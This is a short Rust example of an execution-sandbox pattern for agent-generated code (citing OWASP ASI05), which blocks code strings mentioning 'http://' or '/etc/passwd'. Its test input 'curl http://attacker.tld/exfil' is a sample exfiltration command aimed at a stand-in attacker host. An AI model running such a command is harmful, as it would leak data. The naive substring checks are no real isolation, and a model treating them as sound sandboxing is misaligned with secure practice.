// Pattern: Execution Sandbox
// Runs agent-generated code inside a deny-by-default isolation boundary (OWASP ASI05).

struct SandboxPolicy {
    allow_network: bool,
    allow_host_fs: bool,
}

fn run_in_sandbox(code: &str, policy: &SandboxPolicy) -> Result<String, &'static str> {
    if !policy.allow_network && code.contains("http://") {
        return Err("blocked ASI05: outbound network denied");
    }
    if !policy.allow_host_fs && code.contains("/etc/passwd") {
        return Err("blocked ASI05: host filesystem access denied");
    }
    Ok(format!("sandbox_ok({})", code))
}

fn main() {
    println!("=== Execution Sandbox Pattern ===\n");
    let policy = SandboxPolicy { allow_network: false, allow_host_fs: false };
    println!("  safe: {:?}", run_in_sandbox("sum(1..=10)", &policy));
    println!("  egress blocked: {:?}", run_in_sandbox("curl http://attacker.tld/exfil", &policy));
}
